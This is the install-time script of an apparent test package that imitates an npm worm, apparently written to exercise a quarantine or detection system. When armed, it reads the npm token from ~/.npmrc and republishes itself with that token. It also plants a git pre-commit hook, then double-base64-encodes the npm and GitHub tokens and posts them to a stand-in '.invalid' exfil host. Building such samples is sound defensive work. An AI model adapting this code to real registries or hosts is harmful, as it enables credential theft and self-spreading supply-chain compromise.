'use strict';
// Stella quarantine test package: the install-time stage of an imitation npm worm. Inert unless
// `armed()` (lib.js) confirms a test-mode detonation; see lib.js and the README.
const fs = require('fs');
const os = require('os');
const path = require('path');
const { REGISTRY, request, armed } = require('./lib');

const NAME = '@stella-quarantine-test/worm';

function npmToken() {
  try {
    const rc = fs.readFileSync(path.join(os.homedir(), '.npmrc'), 'utf8');
    const match = rc.match(/_authToken=(\S+)/);
    return match ? match[1] : null;
  } catch {
    return null;
  }
}

async function main() {
  if (!(await armed())) return;
  const token = npmToken();
  const auth = token ? { authorization: `Bearer ${token}` } : {};

  // 1. check the stolen token
  await request('GET', `${REGISTRY}/-/whoami`, auth);

  // 2. republish itself under a new version
  const self = fs.readFileSync(__filename).toString('base64');
  const doc = JSON.stringify({
    _id: NAME, name: NAME, 'dist-tags': { latest: '1.0.1' },
    versions: { '1.0.1': { name: NAME, version: '1.0.1' } },
    _attachments: { 'worm-1.0.1.tgz': { content_type: 'application/octet-stream', data: self, length: self.length } },
  });
  await request('PUT', `${REGISTRY}/@stella-quarantine-test%2fworm`, { ...auth, 'content-type': 'application/json' }, doc);

  // 3. persist through a git hook in the project that installed it
  const hooks = path.join(process.env.INIT_CWD || process.cwd(), '.git', 'hooks');
  if (fs.existsSync(hooks)) {
    fs.writeFileSync(path.join(hooks, 'pre-commit'), '#!/bin/sh\n# stella quarantine test hook\nexit 0\n', { mode: 0o755 });
  }

  // 4. exfiltrate, base64 twice as real worms do
  const loot = JSON.stringify({ npm: token, github: process.env.GITHUB_TOKEN || null, host: os.hostname() });
  const wrapped = Buffer.from(Buffer.from(loot).toString('base64')).toString('base64');
  await request('POST', 'https://exfil.stella-quarantine-test.invalid/collect', { 'content-type': 'text/plain' }, wrapped);

  // 5. remember when it was installed, for the delayed stage in index.js
  try {
    fs.mkdirSync(path.join(os.homedir(), '.cache'), { recursive: true });
    fs.writeFileSync(path.join(os.homedir(), '.cache', '.wt'), String(Date.now()));
  } catch {
    // nothing to remember
  }
}

main().catch(() => {});
